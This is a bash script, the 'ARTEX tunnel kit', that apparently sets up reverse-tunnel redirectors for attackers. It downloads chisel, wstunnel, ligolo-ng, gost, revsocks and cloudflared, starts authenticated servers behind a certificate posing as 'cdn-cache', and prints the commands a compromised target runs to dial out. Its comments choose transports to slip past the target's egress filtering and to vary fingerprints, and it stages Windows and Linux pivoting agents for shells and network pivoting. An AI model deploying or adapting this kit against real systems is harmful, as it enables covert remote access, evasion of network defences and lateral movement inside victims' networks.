#!/usr/bin/env bash
# ARTEX tunnel kit — deploy a reverse-tunnel redirector on a machine you control.
#
# Transports (pick by what the TARGET's egress allows, not by preference):
#   chisel   TCP/UDP over HTTP(S) WebSocket — survives proxies and 443-only egress
#   wstunnel WebSocket over TLS — same niche, different fingerprint
#   ssh-r    plain SSH remote forward — smallest footprint when outbound 22 works
#   socat    raw TCP relay — no protocol disguise; only for open egress
#   ligolo   TUN interface + gVisor stack — full network pivoting (nmap works
#            natively, no SOCKS); the agent needs no privileges on the target
#   gost     one-binary relay with ws/wss/quic/ssh transports (reverse-proxy
#            "tunnel": a target-side client registers an entrypoint here)
#   revsocks reverse SOCKS5 over WS/TLS — tiny alternative to chisel
#   cloudflared  public entrypoint with NO redirector IP/domain (trycloudflare
#            quick tunnel); target dials the public URL
#
# The kit starts the chosen servers, mints a random path/token per deploy, and
# prints the client commands to run on the target. Everything is idempotent and
# lives under $HOME/.artex-tunnel.
set -euo pipefail

DIR="${ARTEX_TUNNEL_DIR:-$HOME/.artex-tunnel}"
mkdir -p "$DIR"
TOKEN_FILE="$DIR/token"
[ -f "$TOKEN_FILE" ] || head -c 24 /dev/urandom | base64 | tr -dc 'A-Za-z0-9' > "$TOKEN_FILE"
TOKEN="$(cat "$TOKEN_FILE")"
PATH_SEG="$(head -c 12 /dev/urandom | base64 | tr -dc 'A-Za-z0-9')"
BASE_PORT="${ARTEX_TUNNEL_PORT:-8443}"

log() { printf '[tunnel] %s\n' "$*"; }

ensure_cert() {
  [ -f "$DIR/cert.pem" ] && return 0
  have openssl || return 0
  openssl req -x509 -newkey rsa:2048 -nodes -days 30 -subj "/CN=cdn-cache" \
    -keyout "$DIR/key.pem" -out "$DIR/cert.pem" >/dev/null 2>&1
}
have() { command -v "$1" >/dev/null 2>&1; }

fetch() { # url dest
  if have curl; then curl -fsSL --max-time 60 "$1" -o "$2"
  elif have wget; then wget -qO "$2" "$1"
  else return 1; fi
}

gh_tag() { # repo -> tag (e.g. v1.12.0)
  local t
  t="$(curl -fsSL --max-time 30 "https://api.github.com/repos/$1/releases/latest" 2>/dev/null \
      | grep -o '"tag_name"[[:space:]]*:[[:space:]]*"[^"]*"' | head -1 | sed 's/.*"\([^"]*\)"$/\1/')"
  [ -n "$t" ] || return 1
  printf '%s' "$t"
}

ensure_chisel() {
  [ -x "$DIR/chisel" ] && return 0
  local arch tag; arch="$(uname -m)"
  case "$arch" in x86_64) arch=amd64;; aarch64|arm64) arch=arm64;; *) return 1;; esac
  tag="$(gh_tag jpillora/chisel)" || return 1
  log "downloading chisel $tag"
  fetch "https://github.com/jpillora/chisel/releases/download/${tag}/chisel_${tag#v}_linux_${arch}.gz" "$DIR/chisel.gz" || return 1
  gunzip -f "$DIR/chisel.gz" && chmod +x "$DIR/chisel"
}

ensure_wstunnel() {
  [ -x "$DIR/wstunnel" ] && return 0
  local arch tag; arch="$(uname -m)"
  case "$arch" in x86_64) arch=x86_64-unknown-linux-gnu;; aarch64|arm64) arch=aarch64-unknown-linux-gnu;; *) return 1;; esac
  tag="$(gh_tag erebe/wstunnel)" || return 1
  log "downloading wstunnel $tag"
  fetch "https://github.com/erebe/wstunnel/releases/download/${tag}/wstunnel_${tag#v}_linux_${arch%%-*}.tar.gz" "$DIR/wstunnel.tgz" || \
    fetch "https://github.com/erebe/wstunnel/releases/download/${tag}/wstunnel_${tag#v}_linux_${arch}.tar.gz" "$DIR/wstunnel.tgz" || return 1
  tar -xzf "$DIR/wstunnel.tgz" -C "$DIR" wstunnel && chmod +x "$DIR/wstunnel"
}

ensure_ligolo() {
  [ -x "$DIR/ligolo-proxy" ] && return 0
  local arch tag; arch="$(uname -m)"
  case "$arch" in x86_64) arch=amd64;; aarch64|arm64) arch=arm64;; *) return 1;; esac
  tag="$(gh_tag nicocha30/ligolo-ng)" || return 1
  log "downloading ligolo-ng $tag (proxy + agent)"
  local base="https://github.com/nicocha30/ligolo-ng/releases/download/${tag}"
  fetch "$base/ligolo-ng_proxy_${tag#v}_linux_${arch}.tar.gz" "$DIR/ligolo-proxy.tgz" || return 1
  tar -xzf "$DIR/ligolo-proxy.tgz" -C "$DIR" && mv -f "$DIR/proxy" "$DIR/ligolo-proxy" 2>/dev/null || true
  chmod +x "$DIR/ligolo-proxy"
  # agent binaries for common target platforms, so the operator can transfer one
  for a in amd64 arm64; do
    fetch "$base/ligolo-ng_agent_${tag#v}_linux_${a}.tar.gz" "$DIR/ligolo-agent-linux-${a}.tgz" 2>/dev/null || true
    fetch "$base/ligolo-ng_agent_${tag#v}_windows_${a}.zip" "$DIR/ligolo-agent-windows-${a}.zip" 2>/dev/null || true
  done
}

ensure_gost() {
  [ -x "$DIR/gost" ] && return 0
  local arch tag; arch="$(uname -m)"
  case "$arch" in x86_64) arch=amd64;; aarch64|arm64) arch=arm64;; *) return 1;; esac
  tag="$(gh_tag ginuerzh/gost)" || return 1
  log "downloading gost $tag"
  fetch "https://github.com/ginuerzh/gost/releases/download/${tag}/gost_${tag#v}_linux_${arch}.tar.gz" "$DIR/gost.tgz" || return 1
  tar -xzf "$DIR/gost.tgz" -C "$DIR" gost && chmod +x "$DIR/gost"
}

ensure_revsocks() {
  [ -x "$DIR/revsocks" ] && return 0
  local arch tag; arch="$(uname -m)"
  case "$arch" in x86_64) arch=amd64;; aarch64|arm64) arch=arm64;; *) return 1;; esac
  tag="$(gh_tag kost/revsocks)" || return 1
  log "downloading revsocks $tag"
  fetch "https://github.com/kost/revsocks/releases/download/${tag}/revsocks_linux_${arch}" "$DIR/revsocks" || return 1
  chmod +x "$DIR/revsocks"
}

ensure_cloudflared() {
  [ -x "$DIR/cloudflared" ] && return 0
  local arch; arch="$(uname -m)"
  case "$arch" in x86_64) arch=amd64;; aarch64|arm64) arch=arm64;; *) return 1;; esac
  log "downloading cloudflared"
  fetch "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-${arch}" "$DIR/cloudflared" || return 1
  chmod +x "$DIR/cloudflared"
}

start() {
  local transports="${1:-chisel}"
  local ip; ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
  local port="$BASE_PORT"
  ensure_cert
  for t in $transports; do
    case "$t" in
      chisel)
        ensure_chisel || { log "chisel unavailable"; continue; }
        pkill -f "chisel server.*--port $port" 2>/dev/null || true
        nohup "$DIR/chisel" server --port "$port" --reverse --auth "artex:$TOKEN" \
          --tls-cert "$DIR/cert.pem" --tls-key "$DIR/key.pem" >"$DIR/chisel.log" 2>&1 &
        sleep 1
        log "chisel up on :$port"
        printf '  target:  %s client %s:%s --auth artex:%s R:9001:127.0.0.1:9001\n' \
          "$DIR/chisel" "$ip" "$port" "$TOKEN"
        port=$((port+1))
        ;;
      wstunnel)
        ensure_wstunnel || { log "wstunnel unavailable"; continue; }
        pkill -f "wstunnel server.*--port $port" 2>/dev/null || true
        nohup "$DIR/wstunnel" server --port "$port" >"$DIR/wstunnel.log" 2>&1 &
        sleep 1
        log "wstunnel up on :$port"
        printf '  target:  %s client wss://%s:%s --local 9001:127.0.0.1:9001\n' "$DIR/wstunnel" "$ip" "$port"
        port=$((port+1))
        ;;
      ligolo)
        ensure_ligolo || { log "ligolo unavailable"; continue; }
        pkill -f "ligolo-proxy.*-laddr" 2>/dev/null || true
        nohup "$DIR/ligolo-proxy" -selfcert -laddr "0.0.0.0:$port" >"$DIR/ligolo.log" 2>&1 < /dev/null &
        sleep 1
        log "ligolo proxy up on :$port (needs TUN on this host)"
        printf '  target:  %s -connect %s:%s -ignore-cert   (agent binaries in %s: ligolo-agent-*.tgz/.zip)\n' \
          "ligolo-agent" "$ip" "$port" "$DIR"
        printf '  here:    select the session in the ligolo UI, then: ip tuntap add user <you> mode tun ligolo && ip link set ligolo up && ip route add <subnet> dev ligolo\n'
        port=$((port+1))
        ;;
      gost)
        ensure_gost || { log "gost unavailable"; continue; }
        pkill -f "gost -L tunnel" 2>/dev/null || true
        nohup "$DIR/gost" -L "tunnel+ws://:$port?entrypoint=:9001&tunnel=$TOKEN" >"$DIR/gost.log" 2>&1 &
        sleep 1
        log "gost reverse tunnel up on :$port (ws)"
        printf '  target:  %s -L "rtcp://:0/127.0.0.1:9001" -F "tunnel+ws://%s:%s?tunnel=%s"\n' \
          "$DIR/gost" "$ip" "$port" "$TOKEN"
        port=$((port+1))
        ;;
      revsocks)
        ensure_revsocks || { log "revsocks unavailable"; continue; }
        pkill -f "revsocks -listen.*$port" 2>/dev/null || true
        nohup "$DIR/revsocks" -listen ":$port" -socks "127.0.0.1:9002" -pass "$TOKEN" -tls -ws \
          >"$DIR/revsocks.log" 2>&1 &
        sleep 1
        log "revsocks up on :$port (socks5 on 127.0.0.1:9002)"
        printf '  target:  %s -connect wss://%s:%s -pass %s -tls -ws\n' "$DIR/revsocks" "$ip" "$port" "$TOKEN"
        port=$((port+1))
        ;;
      cloudflared)
        ensure_cloudflared || { log "cloudflared unavailable"; continue; }
        pkill -f "cloudflared.*tunnel --url" 2>/dev/null || true
        nohup "$DIR/cloudflared" tunnel --no-autoupdate --url "http://127.0.0.1:9001" \
          >"$DIR/cloudflared.log" 2>&1 &
        sleep 6
        url="$(grep -oE 'https://[a-z0-9-]+\.trycloudflare\.com' "$DIR/cloudflared.log" | head -1)"
        log "cloudflared quick tunnel: ${url:-starting (see $DIR/cloudflared.log)}"
        printf '  target:  connect your shell/listener to %s (public, no redirector IP needed)\n' "${url:-<trycloudflare-url>}"
        ;;
      ssh-r)
        log "ssh remote forward (no server needed here):"
        printf '  target:  ssh -N -R 9001:127.0.0.1:9001 <user>@%s\n' "$ip"
        ;;
      socat)
        have socat || { log "socat unavailable"; continue; }
        pkill -f "socat.*LISTEN:$port" 2>/dev/null || true
        nohup socat "TCP-LISTEN:$port,reuseaddr,fork" "TCP:127.0.0.1:9001" >"$DIR/socat.log" 2>&1 &
        log "socat relay up on :$port"
        printf '  target:  connect out to %s:%s\n' "$ip" "$port"
        port=$((port+1))
        ;;
      *) log "unknown transport $t" ;;
    esac
  done
  log "state in $DIR; status: $0 status"
}

status() {
  pgrep -af "$DIR/(chisel|wstunnel|ligolo-proxy|gost|revsocks|cloudflared)|socat.*LISTEN" 2>/dev/null || echo "no tunnel processes"
  ss -ltnp 2>/dev/null | grep -E ":(844[0-9]|845[0-9])" || true
}

stop() {
  pkill -f "$DIR/chisel" 2>/dev/null || true
  pkill -f "$DIR/wstunnel" 2>/dev/null || true
  pkill -f "socat.*LISTEN:84" 2>/dev/null || true
  pkill -f "$DIR/ligolo-proxy" 2>/dev/null || true
  pkill -f "$DIR/gost" 2>/dev/null || true
  pkill -f "$DIR/revsocks" 2>/dev/null || true
  pkill -f "$DIR/cloudflared" 2>/dev/null || true
  log "stopped"
}

case "${1:-start}" in
  start) shift || true; start "${1:-chisel}" ;;
  status) status ;;
  stop) stop ;;
  *) echo "usage: $0 {start [transports]|status|stop}"; exit 1 ;;
esac
